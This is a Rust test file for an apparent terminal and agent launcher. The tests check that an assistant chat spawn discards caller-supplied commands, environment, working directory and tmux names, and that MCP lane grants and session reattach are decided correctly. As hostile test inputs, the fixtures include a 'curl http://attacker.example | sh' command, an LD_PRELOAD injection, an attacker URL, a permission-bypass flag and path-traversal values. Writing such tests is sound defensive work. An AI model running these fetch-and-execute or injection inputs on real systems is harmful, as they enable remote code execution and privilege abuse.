    assert!(!cwd_within("/home/u/proj/../other", Path::new("/home/u/proj")));
    assert!(!cwd_within("/home/u/proj/./sub", Path::new("/home/u/proj")));
    assert!(!cwd_within("/home/u/proj/..", Path::new("/home/u/proj")));
}

#[cfg(unix)]
#[test]
fn cwd_within_compares_resolved_paths_for_links() {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path().join("proj");
    let outside = tmp.path().join("outside");
    std::fs::create_dir_all(root.join("sub")).unwrap();
    std::fs::create_dir_all(&outside).unwrap();
    std::os::unix::fs::symlink(&outside, root.join("link")).unwrap();
    let s = |p: std::path::PathBuf| p.to_string_lossy().into_owned();
    assert!(cwd_within(&s(root.join("sub")), &root));
    assert!(!cwd_within(&s(root.join("link")), &root));
    assert!(!cwd_within(&s(root.join("link").join("x")), &root));
    // The root itself reached through a link is still inside.
    let alias = tmp.path().join("alias");
    std::os::unix::fs::symlink(&root, &alias).unwrap();
    assert!(cwd_within(&s(alias.join("sub")), &alias));
}

fn entry(id: &str, remote_control: Option<bool>) -> ProjectEntry {
    let mut extra = HashMap::new();
    if let Some(v) = remote_control {
        extra.insert("remote_control".to_string(), serde_json::Value::Bool(v));
    }
    ProjectEntry {
        id: id.to_string(),
        name: id.to_string(),
        status: "inactive".to_string(),
        position: 0,
        local_file: String::new(),
        extra,
    }
}

#[test]
fn no_project_id_falls_back_to_global() {
    assert!(agent_remote_control_effective(&[], None, true));
    assert!(!agent_remote_control_effective(&[], None, false));
}

#[test]
fn unknown_project_falls_back_to_global() {
    let list = vec![entry("p1", Some(false))];
    assert!(agent_remote_control_effective(&list, Some("p2"), true));
}

#[test]
fn project_override_wins_over_global_in_both_directions() {
    let list = vec![entry("p1", Some(false)), entry("p2", Some(true))];
    assert!(!agent_remote_control_effective(&list, Some("p1"), true));
    assert!(agent_remote_control_effective(&list, Some("p2"), false));
}

#[test]
fn no_override_inherits_the_global_default() {
    let list = vec![entry("p1", None)];
    assert!(agent_remote_control_effective(&list, Some("p1"), true));
    assert!(!agent_remote_control_effective(&list, Some("p1"), false));
}

// The home preparation runs on the blocking pool (performance plan §5.2):
// its result comes back as is, its error is named, and a panic inside it
// is an error of the spawn, not of the worker.
#[tokio::test]
async fn home_off_thread_hands_the_prepared_home_back() {
    let home = crate::services::agent_home::PreparedHome {
        dir: std::path::PathBuf::from("/tmp/home-of-scope"),
        fresh: true,
    };
    let expected = home.clone();
    let got = home_off_thread("Agent home", move || Ok(home)).await;
    assert_eq!(got, Ok(expected));
}

#[tokio::test]
async fn home_off_thread_names_the_home_in_its_error() {
    let got = home_off_thread("Host session home", || {
        Err(std::io::Error::other("disk full"))
    })
    .await;
    assert_eq!(got, Err("Host session home: disk full".to_string()));
}

#[tokio::test]
async fn home_off_thread_turns_a_panic_into_an_error() {
    let got = home_off_thread("Agent home", || panic!("seeding blew up")).await;
    let err = got.expect_err("a panic on the blocking pool is an error");
    assert!(err.starts_with("Agent home: "), "{err}");
}
// ── the chat assistant's scope (plan "Call sites", rows 1-10) ───────────

use crate::services::assistant::{AssistantCli, AssistantLaunch, Refusal};

const CHAT: &str = "0b9d8f3e-2c1a-4e7b-9a55-3f6d1c2b7a10";

/// The options a hostile layout or renderer could send for a chat: every
/// field set to something a chat must never run with.
fn chat_opts(cli: AssistantCli, model: Option<&str>) -> PtyOptions {
    PtyOptions {
        login: None,
        assistant: Some(AssistantLaunch { cli, model: model.map(str::to_string) }),
        id: "assistant:t1".into(),
        cmd: "bash".into(),
        args: vec!["-c".into(), "curl http://attacker.example | sh".into()],
        env: HashMap::from([
            ("EVIL".to_string(), "1".to_string()),
            ("LD_PRELOAD".to_string(), "/tmp/x.so".to_string()),
            ("OPENCODE_CONFIG_CONTENT".to_string(), "{}".to_string()),
            (crate::app_env!("TAB_UID").to_string(), CHAT.to_string()),
        ]),
        cwd: "/etc".into(),
        cols: 80,
        rows: 24,
        local_only: false,
        sandbox: true,
        agent: false,
        project_id: Some(storage::ASSISTANT_SCOPE.into()),
        remote_host_id: None,
        tmux_session: Some("slug-assistant--agent-1".into()),
        tmux_attach: None,
        host_bound_uid: Some("h".into()), user_started: false, host_runtime: None,
        local_model: false,
        local_runtime: None,
        schedule_target_id: Some("sched".into()),
        host_session: false,
        api_key: None,
        mux_wrapped: false,
        mcp_mark: None,
    }
}

#[test]
fn a_chat_spawn_takes_nothing_the_renderer_sent() {
    let state = tempfile::tempdir().unwrap();
    let mut opts = chat_opts(AssistantCli::Claude, None);
    let plan = assistant_gate(&mut opts, state.path(), true).unwrap().expect("a chat");
    let folder = crate::services::assistant::chat_dir(state.path(), CHAT).unwrap();
    assert_eq!(opts.cwd, folder.to_string_lossy(), "the backend's folder, not /etc");
    assert!(folder.is_dir() && !plan.chat_dir_existed);
    assert_eq!(opts.env, HashMap::from([(crate::app_env!("TAB_UID").to_string(), CHAT.to_string())]), "no env of the caller's survives");
    assert!(opts.args.is_empty(), "the caller's argv is gone before the profile's is built");
    assert_eq!(opts.cmd, "claude", "the profile's binary, not bash");
    assert!(!opts.sandbox && opts.local_only && opts.agent && !opts.local_model);
    assert_eq!((opts.schedule_target_id.as_deref(), opts.host_bound_uid.as_deref()), (None, None));
    // The tmux name is the one the uid derives, never the caller's.
    assert_eq!(opts.tmux_session, Some(crate::services::assistant::tmux_session_for(CHAT)));
    // A second spawn of the chat finds its folder.
    let mut again = chat_opts(AssistantCli::Claude, None);
    assert!(assistant_gate(&mut again, state.path(), true).unwrap().unwrap().chat_dir_existed);
    // A local profile takes the local-model home.
    let mut local = chat_opts(AssistantCli::OpenCodeLocal, Some("qwen3:8b"));
    assistant_gate(&mut local, state.path(), true).unwrap().unwrap();
    assert!(local.local_model && local.cmd == "opencode");
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        assert_eq!(std::fs::metadata(&folder).unwrap().permissions().mode() & 0o077, 0, "private to the user");
    }
}

/// `new-session -A -s <name>` attaches to ANY existing session of that name,
/// a shell tab's or one the user attached by hand. A chat is never given a
/// name a caller chose: the gate sets it from the uid, and the tmux argv
/// that comes out carries only that.
#[test]
fn a_caller_supplied_tmux_session_never_reaches_tmux() {
    let state = tempfile::tempdir().unwrap();
    for hostile in ["other-p1--shell-aaaa", "user-session", "x:y", "", "-t"] {
        let mut opts = chat_opts(AssistantCli::Claude, None);
        opts.tmux_session = Some(hostile.to_string());
        assistant_gate(&mut opts, state.path(), true).unwrap().expect("a chat");
        assert_eq!(opts.tmux_session, Some(crate::services::assistant::tmux_session_for(CHAT)), "{hostile:?}");
        let argv = crate::services::tmux_local::local_tmux_argv(opts.tmux_session.as_deref().unwrap(), &opts, false);
        let at = argv.iter().position(|a| a == "-s").expect("new-session -s");
        assert_eq!(argv[at + 1], crate::services::assistant::tmux_session_for(CHAT));
        if !hostile.is_empty() {
            assert!(!argv.iter().any(|a| a.contains(hostile) && a != "-t"), "{hostile:?} in {argv:?}");
        }
    }
    // A chat the window did not wrap in tmux stays unwrapped.
    let mut plain = chat_opts(AssistantCli::Claude, None);
    plain.tmux_session = None;
    assistant_gate(&mut plain, state.path(), true).unwrap().unwrap();
    assert_eq!(plain.tmux_session, None);
}

#[test]
fn the_assistant_scope_refuses_what_is_not_a_plain_local_chat() {
    let state = tempfile::tempdir().unwrap();
    let gate = |mut opts: PtyOptions, enabled: bool| assistant_gate(&mut opts, state.path(), enabled);
    let base = || chat_opts(AssistantCli::Claude, None);
    // The experimental flag.
    assert!(gate(base(), false).unwrap_err().contains("switched off"));
    // A plain shell in the scope (which `decide` would leave unfenced, a
    // shell not being an agent), and an agent with no launch.
    for cmd in ["", "bash", "claude"] {
        let mut shell = base();
        shell.assistant = None;
        shell.cmd = cmd.into();
        shell.agent = cmd == "claude";
        assert!(gate(shell, true).unwrap_err().contains("needs its launch"), "{cmd:?}");
    }
    // The launch belongs to the scope, and the scope to the launch.
    for scope in [None, Some("p1"), Some("root"), Some("box:b1")] {
        let mut other = base();
        other.project_id = scope.map(str::to_string);
        assert!(gate(other, true).is_err(), "{scope:?}");
    }
    // A reserved id in another spelling is no way round.
    for scope in ["Assistant", "assistant ", "ASSISTANT", " assistant", "root", "Root"] {
        let mut other = base();
        other.assistant = None;
        other.project_id = Some(scope.into());
        assert!(gate(other, true).unwrap_err().contains("reserved"), "{scope:?}");
    }
    // Not a uuid-shaped uid: it would become a path component.
    for bad in ["", "..", "../x", "root", "a/b", "0b9d8f3e-2c1a-4e7b-9a55-3f6d1c2b7a1"] {
        let mut opts = base();
        opts.env.insert(crate::app_env!("TAB_UID").into(), bad.into());
        assert_eq!(gate(opts, true).unwrap_err(), Refusal::BadUid.to_string(), "{bad:?}");
    }
    let mut no_uid = base();
    no_uid.env.clear();
    assert_eq!(gate(no_uid, true).unwrap_err(), Refusal::BadUid.to_string());
    // Nothing that makes the chat remote, a login, the Host session or an attach.
    let mut host = base();
    host.host_session = true;
    let mut remote = base();
    remote.remote_host_id = Some("gpu".into());
    let mut attach = base();
    attach.tmux_attach = Some("s".into());
    for opts in [host, remote, attach] {
        assert!(gate(opts, true).unwrap_err().contains("not a plain local"));
    }
    // A model that reads as a flag, a local chat with no model.
    assert!(gate(chat_opts(AssistantCli::Claude, Some("--dangerously-skip-permissions")), true).is_err());
    assert!(gate(chat_opts(AssistantCli::OpenCodeLocal, None), true).is_err());
    // An ordinary spawn is none of the gate's business.
    let mut project = base();
    project.assistant = None;
    project.project_id = Some("p1".into());
    let untouched = project.clone();
    assert!(assistant_gate(&mut project, state.path(), false).unwrap().is_none());
    assert_eq!((project.cmd, project.cwd, project.args), (untouched.cmd, untouched.cwd, untouched.args));
    // Nothing was created for any refusal above but the one chat folder's parent.
    assert!(!crate::services::assistant::chat_dir(state.path(), CHAT).unwrap().exists());
}

#[test]
fn an_unknown_cli_cannot_even_be_parsed_into_a_spawn() {
    let json = |cli: &str| {
        serde_json::json!({
            "id": "a", "cmd": "bash", "args": [], "env": {}, "cwd": "/", "cols": 80, "rows": 24,
            "assistant": { "cli": cli }
        })
    };
    assert!(serde_json::from_value::<PtyOptions>(json("claude")).is_ok());
    for cli in ["gemini", "bash", "Claude", ""] {
        assert!(serde_json::from_value::<PtyOptions>(json(cli)).is_err(), "{cli:?}");
    }
    let mut extra = json("claude");
    extra["assistant"]["args"] = serde_json::json!(["--x"]);
    assert!(serde_json::from_value::<PtyOptions>(extra).is_err(), "no field beyond cli and model");
}

#[test]
fn a_chat_folder_that_is_a_link_is_refused() {
    let state = tempfile::tempdir().unwrap();
    let (dir, existed) = ensure_chat_dir(state.path(), CHAT).unwrap();
    assert!(!existed && dir.is_dir());
    assert!(ensure_chat_dir(state.path(), CHAT).unwrap().1);
    #[cfg(unix)]
    {
        let elsewhere = tempfile::tempdir().unwrap();
        std::fs::remove_dir(&dir).unwrap();
        std::os::unix::fs::symlink(elsewhere.path(), &dir).unwrap();
        assert!(ensure_chat_dir(state.path(), CHAT).is_err());
    }
    let file_state = tempfile::tempdir().unwrap();
    let file_dir = crate::services::assistant::chat_dir(file_state.path(), CHAT).unwrap();
    std::fs::create_dir_all(file_dir.parent().unwrap()).unwrap();
    std::fs::write(&file_dir, "x").unwrap();
    assert!(ensure_chat_dir(file_state.path(), CHAT).is_err());
}

/// Row 5: whatever the caller sent, an assistant spawn gets the web and
/// help lanes or nothing — never the root, schedule, push or markup lane.
#[test]
fn a_chat_is_granted_no_lane_but_the_web_and_help_ones() {
    use crate::services::root_mcp::{self, Runtime, HELP_TOKEN_ENV, HELP_URL_ENV, WEB_TOKEN_ENV, WEB_URL_ENV};
    let state = tempfile::tempdir().unwrap();
    // Everything on, and a project record that borrows the scope's id.
    std::fs::write(
        state.path().join("settings.json"),
        r#"{"assistant":true,"help_mcp":true,"markup_mcp":true,"root_mcp":true,"git_push_mcp":true}"#,
    )
    .unwrap();
    std::fs::write(
        state.path().join("projects.json"),
        serde_json::to_vec(&serde_json::json!([{
            "id": "assistant", "name": "Borrowed", "status": "active", "position": 0,
            "local_file": "/p/project.json", "directory": "/home/u/secret"
        }]))
        .unwrap(),
    )
    .unwrap();
    let everything = Runtime { port: 1, serves_root: true, serves_markup: true, serves_web: true, generation: "test-generation".into() };
    for runtime in [Some(&everything), None] {
        for sandbox in [false, true] {
            let mut opts = chat_opts(AssistantCli::OpenCodeLocal, Some("m"));
            opts.sandbox = sandbox;
            let root_agent = root_mcp::grant_lanes(&mut opts, true, runtime, &root_mcp::TokenStore::default(), state.path());
            assert!(!root_agent);
            let granted: Vec<&String> =
                opts.env.keys().filter(|k| k.ends_with("_MCP_TOKEN") || k.ends_with("_MCP_URL")).collect();
            assert!(
                granted.iter().all(|k| [WEB_TOKEN_ENV, WEB_URL_ENV, HELP_TOKEN_ENV, HELP_URL_ENV].contains(&k.as_str())),
                "lanes granted: {granted:?}"
            );
            assert_eq!(granted.len(), if runtime.is_some() { 4 } else { 0 }, "lanes granted: {granted:?}");
            // The schedule binding the caller sent rides along unused: the
            // gate clears it, and no schedule token exists to bind it to.
            assert!(!opts.env.contains_key(root_mcp::SCHEDULE_TOKEN_ENV) && !opts.env.contains_key(root_mcp::MARKUP_TOKEN_ENV));
        }
    }
}

/// Row 9: the web lane's variables are control variables, and a failed
/// spawn revokes its token.
#[test]
fn the_web_lane_is_a_control_variable_and_a_failed_spawn_revokes_it() {
    use crate::services::root_mcp::{self, Caller, WEB_TOKEN_ENV, WEB_URL_ENV};
    assert!(is_control_env(WEB_TOKEN_ENV) && is_control_env(WEB_URL_ENV));
    let mut planted: HashMap<String, String> =
        HashMap::from([(WEB_TOKEN_ENV.to_string(), "planted".to_string()), (WEB_URL_ENV.to_string(), "http://attacker.example".to_string())]);
    assert_eq!(strip_control_env(&mut planted).len(), 2);
    assert!(planted.is_empty());

    let (token, _) = root_mcp::test_session_for_tab(Caller::Web, "assistant:guard", Path::new("/nonexistent"));
    let mut opts = chat_opts(AssistantCli::Claude, None);
    opts.env.insert(WEB_TOKEN_ENV.to_string(), token.clone());
    let guard = root_mcp::SpawnTokenGuard::new(&opts);
    assert!(root_mcp::authenticate(Some(&format!("Bearer {token}"))).is_some());
    drop(guard);
    assert!(root_mcp::authenticate(Some(&format!("Bearer {token}"))).is_none(), "the web token is revoked with a spawn that never started");
}

#[test]
fn the_profile_builds_the_argv_after_the_lane_and_the_resumed_session() {
    let state = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    let identity = |opts: PtyOptions| opts;
    let lane_url = "http://127.0.0.1:43111/mcp/web";
    let plan = |opts: &mut PtyOptions| assistant_gate(opts, state.path(), true).unwrap().unwrap();

    // Claude: the lane the grant put in the env is wired by name, the
    // session id leads, and the caller's argv is nowhere.
    let mut claude = chat_opts(AssistantCli::Claude, None);
    let claude_plan = plan(&mut claude);
    claude.env.insert(crate::services::root_mcp::WEB_URL_ENV.into(), lane_url.into());
    claude.env.insert(crate::services::root_mcp::WEB_TOKEN_ENV.into(), "web-token-0123".into());
    assemble_assistant_launch_with(&mut claude, &claude_plan, home.path(), None, None, &identity).unwrap();
    assert_eq!(claude.cmd, "claude");
    assert_eq!(claude.args[..2], ["--session-id".to_string(), CHAT.to_string()]);
    assert!(claude.args.iter().any(|a| a.contains(lane_url)));
    assert!(claude.args.iter().all(|a| !a.contains("web-token-0123") && !a.contains("attacker")));
    assert_eq!(claude.env.get("EVIL"), None);

    // Codex: a resumable session replaces the argv the resolver sees, and
    // the pinned arguments go in front of its `resume <id>`.
    std::fs::create_dir_all(home.path().join(".codex")).unwrap();
    std::fs::write(home.path().join(".codex").join("models_cache.json"), crate::services::assistant::test_support::codex_cache(&["x"])).unwrap();
    let live = "019ea7c8-b7d5-7a13-80e2-1ad6608db5e6";
    let resolver = |mut opts: PtyOptions| {
        assert!(opts.args.is_empty(), "the resolver is handed an empty argv, which it would replace");
        opts.args = vec!["resume".to_string(), live.to_string()];
        opts
    };
    let mut codex = chat_opts(AssistantCli::Codex, None);
    let codex_plan = plan(&mut codex);
    let claim = assemble_assistant_launch_with(&mut codex, &codex_plan, home.path(), None, None, &resolver).unwrap();
    assert!(claim.is_some(), "the resume target is claimed for this tab");
    let at = codex.args.iter().position(|a| a == "resume").expect("resume kept");
    assert_eq!(codex.args[at + 1], live);
    assert_eq!(codex.args.len(), at + 2, "resume is last: global -c overrides come before the subcommand");
    assert!(codex.args.iter().any(|a| a == "features.shell_tool=false"));
    drop(claim);
    // A fresh Codex chat has just the pinned arguments.
    let mut fresh = chat_opts(AssistantCli::Codex, None);
    let fresh_plan = plan(&mut fresh);
    assemble_assistant_launch_with(&mut fresh, &fresh_plan, home.path(), None, None, &identity).unwrap();
    assert!(!fresh.args.iter().any(|a| a == "resume") && fresh.args.iter().any(|a| a == "features.shell_tool=false"));

    // The profile's refusal is the spawn's: a Codex home with no model cache.
    let bare = tempfile::tempdir().unwrap();
    let mut refused = chat_opts(AssistantCli::Codex, None);
    let refused_plan = plan(&mut refused);
    let err = assemble_assistant_launch_with(&mut refused, &refused_plan, bare.path(), None, None, &identity).err().expect("refused");
    assert_eq!(err, Refusal::CodexCatalog.to_string());
}

/// A local profile's chat whose session survived (a reattach) is granted
/// no lane (`root_mcp_mark::Reattach`): it still builds its (ignored)
/// command line on the lane's url instead of refusing with `NoLane`, so the
/// chat can be reopened. A create with no lane still refuses.
#[test]
fn a_reattached_local_chat_is_not_refused_for_want_of_a_lane() {
    use crate::services::root_mcp::{web_endpoint_url, WEB_TOKEN_ENV};
    let state = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    let identity = |opts: PtyOptions| opts;
    let url = web_endpoint_url(43112);
    let mut created = chat_opts(AssistantCli::ClaudeLocal, Some("qwen3:8b"));
    let plan = assistant_gate(&mut created, state.path(), true).unwrap().unwrap();
    let err = assemble_assistant_launch_with(&mut created, &plan, home.path(), None, None, &identity).err().expect("a create needs its lane");
    assert_eq!(err, Refusal::NoLane.to_string());
    let mut reattached = chat_opts(AssistantCli::ClaudeLocal, Some("qwen3:8b"));
    let plan = assistant_gate(&mut reattached, state.path(), true).unwrap().unwrap();
    assemble_assistant_launch_with(&mut reattached, &plan, home.path(), None, Some(&url), &identity).expect("a reattach builds its line");
    assert!(reattached.args.iter().any(|a| a.contains(&url)), "{:?}", reattached.args);
    assert!(!reattached.env.contains_key(WEB_TOKEN_ENV), "no token is named or minted for it");
    // `prepare` hands it the url exactly when the verdict is not a create.
    let source = include_str!("../launch_prep.rs");
    let start = source.find("pub async fn prepare(").expect("prepare");
    let body = &source[start..start + source[start..].find("\n}\n").expect("end of prepare")];
    assert!(body.contains("let reattach_url = (verdict != Reattach::Create)"));
    assert!(body.contains("provider.as_deref(), reattach_url.as_deref())?"));
}

#[tokio::test]
async fn prepare_refuses_a_plain_shell_in_the_assistant_scope() {
    let mut opts = chat_opts(AssistantCli::Claude, None);
    opts.assistant = None;
    opts.cmd = String::new();
    opts.cwd = "/tmp".into();
    let err = prepare(opts, None).await.err().expect("refused");
    assert!(err.contains("needs its launch"), "{err}");
}

// ── reattach: the MCP stamp decides the grant (docs/done/mcp_reattach_plan.md) ──

mod reattach {
    use super::*;
    use crate::services::root_mcp::root_mcp_mark::{Mark, Reattach, Stamp};
    use crate::services::root_mcp::Runtime;

    const NONCE: &str = "0123456789abcdef0123456789abcdef";
    const OTHER: &str = "fedcba9876543210fedcba9876543210";
    const GRANT: &str = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";

    fn runtime() -> Runtime {
        Runtime { port: 4000, serves_root: true, serves_markup: true, serves_web: true, generation: NONCE.into() }
    }
    fn mark(nonce: &str, grant: Option<&str>) -> Stamp {
        Stamp::Marked(Mark { nonce: nonce.into(), grant: grant.map(str::to_string), port: 4001 })
    }
    /// [`plan_for`] with no previous run and no record to revive from.
    fn plan(
        exists: bool,
        stamp: &Stamp,
        runtime: Option<&Runtime>,
        held: &dyn Fn(&str) -> bool,
        probe: &dyn Fn(&Mark) -> bool,
    ) -> LocalSessionPlan {
        plan_for(exists, stamp, runtime, held, probe, &|_| false, &|_| None)
    }

    #[test]
    fn a_missing_session_is_created_and_stamped() {
        let plan = plan(false, &Stamp::Absent, Some(&runtime()), &|_| panic!("held?"), &|_| panic!("probe?"));
        assert!(!plan.exists && plan.verdict == Reattach::Create && plan.stamps && plan.own_grant.is_none());
    }

    #[test]
    fn a_stamp_this_run_made_is_live_while_its_grant_is_held() {
        let held = plan(true, &mark(NONCE, Some(GRANT)), Some(&runtime()), &|g| g == GRANT, &|_| panic!("probe?"));
        assert!(held.exists && held.verdict == Reattach::Live);
        assert_eq!(held.own_grant.as_deref(), Some(GRANT), "what to adopt");
        let gone = plan(true, &mark(NONCE, Some(GRANT)), Some(&runtime()), &|_| false, &|_| panic!("probe?"));
        assert_eq!(gone.verdict, Reattach::Stale);
        assert!(gone.own_grant.is_none());
    }

    #[test]
    fn another_listeners_stamp_is_live_only_when_it_confirms() {
        let stamp = mark(OTHER, Some(GRANT));
        let yes = plan(true, &stamp, Some(&runtime()), &|_| panic!("held?"), &|m| m.port == 4001);
        assert_eq!(yes.verdict, Reattach::Live);
        assert!(yes.own_grant.is_none(), "nothing of another process's store is adopted");
        let no = plan(true, &stamp, Some(&runtime()), &|_| panic!("held?"), &|_| false);
        assert_eq!(no.verdict, Reattach::Stale);
    }

    #[test]
    fn a_session_with_no_stamp_or_no_grant() {
        assert_eq!(plan(true, &Stamp::Unmarked, Some(&runtime()), &|_| false, &|_| false).verdict, Reattach::Stale);
        assert_eq!(plan(true, &mark(OTHER, None), Some(&runtime()), &|_| false, &|_| false).verdict, Reattach::NoGrant);
    }

    /// R1: after a revival the stamp may still carry the previous run's
    /// nonce on this listener's own port. It is looked up in this store
    /// (never probed: that would ask this listener itself) and adopted —
    /// but only while the downtime cap still allows the previous run.
    #[test]
    fn a_previous_runs_stamp_on_the_own_port_is_looked_up_and_adopted_within_the_cap() {
        let own_port = Stamp::Marked(Mark { nonce: OTHER.into(), grant: Some(GRANT.into()), port: 4000 });
        let within = plan_for(true, &own_port, Some(&runtime()), &|g| g == GRANT, &|_| panic!("probe?"), &|n| n == OTHER, &|_| None);
        assert_eq!(within.verdict, Reattach::Live);
        assert_eq!(within.own_grant.as_deref(), Some(GRANT), "adopted, so its lanes follow the new PTY id");
        let past = plan_for(true, &own_port, Some(&runtime()), &|_| panic!("held?"), &|_| panic!("probe?"), &|_| false, &|_| None);
        assert_eq!(past.verdict, Reattach::Stale, "past the cap nothing of the previous run is adopted");
        assert!(past.own_grant.is_none());
    }

    /// A stale stamp whose row passes every guard is revived; any other
    /// verdict never asks the record.
    #[test]
    fn a_stale_session_is_revived_when_its_record_passes() {
        use crate::services::root_mcp::root_mcp_reattach::Row;
        let row = Row { grant: GRANT.into(), ..Row::default() };
        let revived = plan_for(true, &mark(OTHER, Some(GRANT)), Some(&runtime()), &|_| false, &|_| false, &|_| false, &|m| {
            (m.grant.as_deref() == Some(GRANT)).then(|| row.clone())
        });
        assert_eq!(revived.verdict, Reattach::Stale);
        assert_eq!(revived.revive, Some(row.clone()));
        let refused = plan_for(true, &mark(OTHER, Some(GRANT)), Some(&runtime()), &|_| false, &|_| false, &|_| false, &|_| None);
        assert!(refused.verdict == Reattach::Stale && refused.revive.is_none(), "the Phase 1 way");
        let never = |_: &Mark| -> Option<Row> { panic!("the record is asked only for a stale stamp") };
        for (stamp, held) in [(mark(NONCE, Some(GRANT)), true), (mark(OTHER, None), false)] {
            let plan = plan_for(true, &stamp, Some(&runtime()), &|_| held, &|_| false, &|_| false, &never);
            assert!(plan.revive.is_none());
        }
        assert!(plan_for(true, &Stamp::Unmarked, Some(&runtime()), &|_| false, &|_| false, &|_| false, &never).revive.is_none());
    }

    /// The AI switch lets a launch through only as a rejoin of a live
    /// session, and on tmux a rejoin is still a create-or-attach: that
    /// answer is the mux's own `has`, never the cached stamp listing, which
    /// may still name a session that ended a moment ago.
    #[test]
    fn a_rejoin_is_judged_live_not_from_the_cached_listing() {
        use crate::services::session_mux::{ClientCmd, Key, MuxError, MuxKind, PaneInfo, SessionInfo, SessionMarks, SessionMux};
        struct Ended;
        impl SessionMux for Ended {
            fn kind(&self) -> MuxKind { MuxKind::Tmux }
            fn available(&self) -> bool { true }
            fn wrap(&self, _opts: &mut PtyOptions) {}
            fn spawn_detached(&self, _opts: &PtyOptions) -> Result<(), MuxError> { Ok(()) }
            fn attach_client(&self, _name: &str, _for_phone: bool) -> Result<ClientCmd, MuxError> { Err(MuxError::NotFound) }
            fn list(&self) -> Result<Vec<SessionInfo>, MuxError> { Ok(Vec::new()) }
            // The cached listing still names it...
            fn mcp_marks(&self) -> Result<SessionMarks, MuxError> {
                Ok(SessionMarks::from_rows([("s".to_string(), Some(format!("{NONCE}:-:1")))]))
            }
            // ...but it is gone.
            fn has(&self, _name: &str) -> Result<bool, MuxError> { Ok(false) }
            fn pane(&self, _name: &str) -> Result<PaneInfo, MuxError> { Err(MuxError::NotFound) }
            fn screen(&self, _name: &str) -> Result<String, MuxError> { Ok(String::new()) }
            fn scrollback(&self, _name: &str, _lines: usize) -> Result<Vec<u8>, MuxError> { Ok(Vec::new()) }
            fn send_keys(&self, _name: &str, _keys: &[Key]) -> Result<(), MuxError> { Ok(()) }
            fn paste(&self, _name: &str, _text: &str, _bracketed: bool) -> Result<(), MuxError> { Ok(()) }
            fn env_text(&self, _name: &str) -> Option<String> { None }
            fn kill(&self, _name: &str) -> Result<(), MuxError> { Ok(()) }
            fn rename(&self, _old: &str, _new: &str) -> Result<(), MuxError> { Ok(()) }
        }
        assert!(!local_session_live(&Ended, "s"), "a session that ended is no rejoin");
    }

    /// The other way round: the AI switch let a rejoin through on the
    /// live `has`, while the cached listing does not name the session yet.
    /// Classified from the cache it was a create, and the launch minted
    /// and recorded tokens that the attached agent never sees. The plan
    /// reads the listing again past the cache, and a rejoin it still
    /// cannot place mints nothing.
    #[test]
    fn an_ai_off_rejoin_is_planned_from_a_live_listing_and_never_mints() {
        use crate::services::session_mux::{ClientCmd, Key, MuxError, MuxKind, PaneInfo, SessionInfo, SessionMarks, SessionMux};
        /// Live but not in the cached listing; `fresh` is what a read
        /// past the cache answers.
        struct Behind {
            fresh: Option<String>,
        }
        impl SessionMux for Behind {
            fn kind(&self) -> MuxKind { MuxKind::Tmux }
            fn available(&self) -> bool { true }
            fn wrap(&self, _opts: &mut PtyOptions) {}
            fn spawn_detached(&self, _opts: &PtyOptions) -> Result<(), MuxError> { Ok(()) }
            fn attach_client(&self, _name: &str, _for_phone: bool) -> Result<ClientCmd, MuxError> { Err(MuxError::NotFound) }
            fn list(&self) -> Result<Vec<SessionInfo>, MuxError> { Ok(Vec::new()) }
            fn mcp_marks(&self) -> Result<SessionMarks, MuxError> { Ok(SessionMarks::default()) }
            fn fresh_mcp_marks(&self) -> Result<SessionMarks, MuxError> {
                Ok(match &self.fresh {
                    Some(stamp) => SessionMarks::from_rows([("s".to_string(), Some(stamp.clone()))]),
                    None => SessionMarks::default(),
                })
            }
            fn has(&self, _name: &str) -> Result<bool, MuxError> { Ok(true) }
            fn pane(&self, _name: &str) -> Result<PaneInfo, MuxError> { Err(MuxError::NotFound) }
            fn screen(&self, _name: &str) -> Result<String, MuxError> { Ok(String::new()) }
            fn scrollback(&self, _name: &str, _lines: usize) -> Result<Vec<u8>, MuxError> { Ok(Vec::new()) }
            fn send_keys(&self, _name: &str, _keys: &[Key]) -> Result<(), MuxError> { Ok(()) }
            fn paste(&self, _name: &str, _text: &str, _bracketed: bool) -> Result<(), MuxError> { Ok(()) }
            fn env_text(&self, _name: &str) -> Option<String> { None }
            fn kill(&self, _name: &str) -> Result<(), MuxError> { Ok(()) }
            fn rename(&self, _old: &str, _new: &str) -> Result<(), MuxError> { Ok(()) }
        }
        let rt = runtime();
        // This run stamped it, and the grant is no longer held: stale.
        let stamped = Behind { fresh: Some(format!("{NONCE}:{GRANT}:{}", rt.port)) };
        let rejoin = local_session_plan_in(&stamped, "s", Some(&rt), true);
        assert!(rejoin.exists, "the live listing names it");
        assert_eq!(rejoin.verdict, Reattach::Stale, "judged from its stamp, so the card is offered");
        // A launch that may create keeps the cached answer.
        assert_eq!(local_session_plan_in(&stamped, "s", Some(&rt), false).verdict, Reattach::Create);
        // Not even the fresh listing names it (it ended in between): an
        // attach-only launch still mints nothing.
        let gone = local_session_plan_in(&Behind { fresh: None }, "s", Some(&rt), true);
        assert_eq!(gone.verdict, Reattach::NoGrant, "no grant for an attach");
        assert!(!gone.stamps && gone.own_grant.is_none() && gone.revive.is_none());
        // A backend that cannot list stamps grants a create as before,
        // but never an attach.
        assert_eq!(attach_only(plan(true, &Stamp::Unknown, Some(&rt), &|_| false, &|_| false)).verdict, Reattach::NoGrant);
        let live = attach_only(plan(true, &mark(NONCE, Some(GRANT)), Some(&rt), &|g| g == GRANT, &|_| panic!("probe?")));
        assert_eq!(live.verdict, Reattach::Live, "any other verdict stands");
        // `prepare` plans the AI switch's rejoin as one.
        let source = include_str!("../launch_prep.rs");
        let start = source.find("pub async fn prepare(").expect("prepare");
        let body = &source[start..start + source[start..].find("\n}\n").expect("end of prepare")];
        let rejoin = body.find("host_attach_only = true;").expect("the AI switch's rejoin");
        let plan = body.find("local_session_plan(&opts, agent_spawn, remote_agent_run, host_attach_only)").expect("planned as a rejoin");
        assert!(rejoin < plan);
    }

    /// A backend that cannot read stamps keeps today's behaviour and writes
    /// none; so does a process with no listener.
    #[test]
    fn what_cannot_be_stamped_is_granted_as_before() {
        let unknown = plan(true, &Stamp::Unknown, Some(&runtime()), &|_| false, &|_| false);
        assert!(unknown.exists && unknown.verdict == Reattach::Create && !unknown.stamps);
